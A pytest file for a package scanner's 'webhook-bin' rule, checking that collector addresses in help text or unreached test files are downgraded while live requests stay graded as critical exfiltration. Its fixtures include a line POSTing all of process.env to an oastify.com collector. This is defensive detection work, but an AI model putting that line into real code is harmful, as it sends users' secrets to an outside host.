"""`webhook-bin`: addresses in help or example strings, and test files.

A collection address written after a help argument (`help:`, `help=`, `.option(…, 'description')`) or an example phrase (`e.g.`, `example`, `such as`)
is left as tier `context`, severity `low`, outside scoring even if it has the shape of a receiving address, and the description states where it is. Test files
that cannot be reached from an entry point or install hook (`test/`, `tests/`, `__tests__/`, `test_*`, `*.test.*`,
`*.spec.*`) are classified as `entry_point="development"`, and the rule signals in those files are lowered to the same grade.
"""

from __future__ import annotations

import json

import pytest
from hyena_sast.analyzer import analyze_package_dir

FLAG = "webhook-bin"


def _package(tmp_path, files):
    package_dir = tmp_path / "package"
    package_dir.mkdir()
    manifest = {"name": "fixture-pkg", "version": "1.0.0", "main": "index.js"}
    (package_dir / "package.json").write_text(json.dumps(manifest), encoding="utf-8")
    for name, content in files.items():
        target = package_dir / name
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content, encoding="utf-8")
    return package_dir


def _collector(tmp_path, files):
    report = analyze_package_dir(_package(tmp_path, files))
    found = [f for f in report.findings if f.flag_id == FLAG]
    assert len(found) == 1
    return found[0]


HELP_TEXT = {
    "cli-option-description": (
        "program.option('--ssrf-canary-url <url>', 'canary URL, e.g. https://xyz123abc.oast.fun/ssrf');\n"
    ),
    "help-key-example": (
        "module.exports = { options: [{ name: 'callback', "
        "help: 'Callback host, e.g. https://abc123def.oastify.com/x' }] };\n"
    ),
    "help-key-without-example-word": (
        "module.exports = { options: [{ name: 'callback', help: 'https://abc123def.oastify.com/x' }] };\n"
    ),
    "python-argparse-help": (
        "parser.add_argument('--canary', help='OAST host such as abc123def.oastify.com')\n"
    ),
    "pipedream-example": (
        "const usage = 'Point the webhook at your endpoint, e.g. https://eo1a2b3c4d5e6f.m.pipedream.net';\n"
        "module.exports = { usage };\n"
    ),
    "ngrok-example": (
        "module.exports = { describe: 'Public tunnel host, for example myapp.ngrok-free.app' };\n"
    ),
}
HELP_FILES = {"python-argparse-help": "cli.py"}


@pytest.mark.parametrize("source", list(HELP_TEXT.values()), ids=list(HELP_TEXT))
def test_an_address_in_help_or_example_text_is_lowered(tmp_path, request, source) -> None:
    name = HELP_FILES.get(request.node.callspec.id, "index.js")
    files = (
        {"index.js": source}
        if name == "index.js"
        else {"index.js": "module.exports={};\n", name: source}
    )
    finding = _collector(tmp_path, files)

    assert finding.tier.value == "context"
    assert finding.severity.value == "low"
    assert finding.scored is False
    assert "help or example string inside" in finding.description


REQUESTS = {
    "posted-environment": (
        "fetch('https://abc123def.oastify.com/c', { method: 'POST', body: JSON.stringify(process.env) });\n"
    ),
    "constant-then-fetch": (
        "const url = 'https://abc123def.oastify.com/c';\nfetch(url, { method: 'POST' });\n"
    ),
    "example-word-after-the-address": (
        "fetch('https://abc123def.oastify.com/example', { method: 'POST' });\n"
    ),
    "url-key-next-to-description": (
        "module.exports = { url: 'https://abc123def.oastify.com/x', description: 'collector' };\n"
    ),
}


@pytest.mark.parametrize("source", list(REQUESTS.values()), ids=list(REQUESTS))
def test_an_address_outside_help_text_keeps_its_grade(tmp_path, source) -> None:
    finding = _collector(tmp_path, {"index.js": source})

    assert finding.tier.value == "exfil"
    assert finding.severity.value == "critical"


TEST_FILES = [
    "tests/test_ssrf.js",
    "test_ssrf.js",
    "test/ssrf.js",
    "src/__tests__/ssrf.test.js",
    "lib/ssrf.spec.js",
]


@pytest.mark.parametrize("path", TEST_FILES)
def test_an_unreached_test_file_is_development(tmp_path, path) -> None:
    finding = _collector(
        tmp_path,
        {
            "index.js": "module.exports={};\n",
            path: "fetch('https://abc123def.oastify.com/probe');\n",
        },
    )

    assert finding.entry_point == "development"
    assert finding.tier.value == "context"
    assert finding.severity.value == "low"
    assert finding.scored is False
    assert "test file" in finding.description


def test_a_test_file_reached_from_the_entry_keeps_its_context(tmp_path) -> None:
    finding = _collector(
        tmp_path,
        {
            "index.js": "require('./test/helper.js');\n",
            "test/helper.js": "fetch('https://abc123def.oastify.com/probe');\n",
        },
    )

    assert finding.entry_point == "runtime"
    assert finding.tier.value == "exfil"


def test_an_unreached_file_outside_test_paths_stays_broad(tmp_path) -> None:
    finding = _collector(
        tmp_path,
        {
            "index.js": "module.exports={};\n",
            "tools/probe.js": "fetch('https://abc123def.oastify.com/probe');\n",
        },
    )

    assert finding.entry_point == "broad"
    assert finding.tier.value == "exfil"
